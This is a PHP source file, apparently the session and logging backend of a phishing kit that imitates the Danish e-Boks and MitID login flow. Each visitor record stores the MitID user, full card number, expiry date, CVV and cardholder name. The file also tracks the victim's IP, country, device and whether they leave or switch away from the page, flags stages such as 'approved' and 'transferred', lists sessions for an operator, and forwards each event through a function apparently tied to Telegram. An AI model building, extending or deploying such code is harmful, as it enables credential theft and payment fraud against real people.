<?php
declare(strict_types=1);

const SESS_GUARD = "<?php exit; ?>\n";

function sess_file(string $sid): string
{
    return SESS_DIR . '/' . $sid . '.php';
}

function sess_blank(string $sid): array
{
    return [
        'id' => $sid, 'created' => iso_now(), 'last_seen' => iso_now(),
        'ip' => client_ip(), 'ua' => user_agent(), 'country' => geo_country(),
        'device' => device_label(), 'stage' => 'eboks_login',
        'mitid_user' => '', 'card' => ['num' => '', 'exp' => '', 'cvv' => '', 'name' => '', 'brand' => '', 'last4' => ''],
        'sagsnr' => '', 'merchant' => DEFAULT_MERCHANT, 'code' => '', 'ref' => '',
        'amount' => DEFAULT_AMOUNT, 'notes' => '', 'nav' => null, 'qr_at' => null,
        'presence' => ['leaves' => 0, 'left_at' => null, 'dwell' => 0, 'last_stage' => '', 'focused' => true, 'acked' => null],
        'checks' => ['id_entered' => false, 'card' => false, 'scanned' => false, 'approved' => false, 'transferred' => false],
        'notified' => ['approved' => false, 'transfer' => false, 'left' => false],
        'events' => [],
    ];
}

function sess_create(): array
{
    $sid  = random_id(16);
    $data = sess_blank($sid);
    sess_write($sid, $data);
    setcookie(SID_COOKIE, $sid, [
        'expires' => time() + SID_TTL, 'path' => '/',
        'secure' => is_https(), 'httponly' => true, 'samesite' => 'Lax',
    ]);
    $_COOKIE[SID_COOKIE] = $sid;
    return $data;
}

function sess_read(string $sid): ?array
{
    if (!valid_sid($sid)) { return null; }
    $file = sess_file($sid);
    if (!is_file($file)) { return null; }
    $raw = @file_get_contents($file);
    if (!is_string($raw) || $raw === '') { return null; }
    if (str_starts_with($raw, SESS_GUARD)) { $raw = substr($raw, strlen(SESS_GUARD)); }
    $data = json_decode($raw, true);
    return is_array($data) && isset($data['id']) ? $data : null;
}

function sess_write(string $sid, array $data): bool
{
    if (!valid_sid($sid)) { return false; }
    if (!is_dir(SESS_DIR)) { @mkdir(SESS_DIR, 0755, true); }
    $data['last_seen'] = iso_now();
    $file = sess_file($sid);
    $tmp  = $file . '.tmp';
    $json = json_encode($data, JSON_UNESCAPED_UNICODE | JSON_PRETTY_PRINT);
    if ($json === false) { return false; }
    if (@file_put_contents($tmp, SESS_GUARD . $json, LOCK_EX) === false) { return false; }
    return @rename($tmp, $file);
}

function sess_patch(string $sid, callable $fn): array
{
    $data = sess_read($sid) ?? sess_blank($sid);
    $data = (array) $fn($data);
    sess_write($sid, $data);
    return $data;
}

function sess_all(int $limit = 300): array
{
    $out = [];
    foreach (glob(SESS_DIR . '/*.php') ?: [] as $file) {
        $raw = @file_get_contents($file);
        if (!is_string($raw) || $raw === '') { continue; }
        if (str_starts_with($raw, SESS_GUARD)) { $raw = substr($raw, strlen(SESS_GUARD)); }
        $data = json_decode($raw, true);
        if (is_array($data) && isset($data['id'])) { $out[] = $data; }
    }
    usort($out, static fn(array $a, array $b): int => strcmp(
        (string) ($b['last_seen'] ?? ''),
        (string) ($a['last_seen'] ?? '')
    ));
    return array_slice($out, 0, $limit);
}

function sess_delete(string $sid): bool
{
    if (!valid_sid($sid)) { return false; }
    if (is_file(sess_file($sid))) { @unlink(sess_file($sid)); }
    return true;
}

function sess_prune(int $keep = SESSION_KEEP): void
{
    $files = glob(SESS_DIR . '/*.php') ?: [];
    if (count($files) <= $keep) { return; }
    usort($files, static fn(string $a, string $b): int => filemtime($a) <=> filemtime($b));
    foreach (array_slice($files, 0, count($files) - $keep) as $old) { @unlink($old); }
}

function visitor(bool $create = true): ?array
{
    $sid = (string) ($_COOKIE[SID_COOKIE] ?? '');
    $s   = valid_sid($sid) ? sess_read($sid) : null;
    if ($s !== null) { return $s; }
    return $create ? sess_create() : null;
}

function log_event(string $type, array $ctx = [], ?string $sid = null): void
{
    if (!is_dir(LOG_DIR)) { @mkdir(LOG_DIR, 0755, true); }
    $line = sprintf("%s\t%s\t%s\t%s\t%s\t%s\n", iso_now(), $type, $sid ?: '-',
        client_ip(), geo_country(), json_encode($ctx, JSON_UNESCAPED_UNICODE));
    @file_put_contents(LOG_DIR . '/' . date('Y-m-d') . '.log', $line, FILE_APPEND | LOCK_EX);
}

function log_prune(int $days = LOG_KEEP_DAYS): void
{
    $limit = time() - $days * 86400;
    foreach (glob(LOG_DIR . '/*.log') ?: [] as $file) {
        if (filemtime($file) < $limit) { @unlink($file); }
    }
}

function track(string $sid, string $type, array $ctx = [], ?string $stage = null): void
{
    $snap = sess_patch($sid, static function (array $d) use ($type, $ctx, $stage): array {
        if ($stage !== null) { $d['stage'] = $stage; }
        $d['events'][] = ['t' => iso_now(), 'type' => $type, 'ctx' => $ctx];
        if (count($d['events']) > 60) { $d['events'] = array_slice($d['events'], -60); }
        return $d;
    });
    log_event($type, $ctx, $sid);
    tg_event($snap, $type, $ctx);
}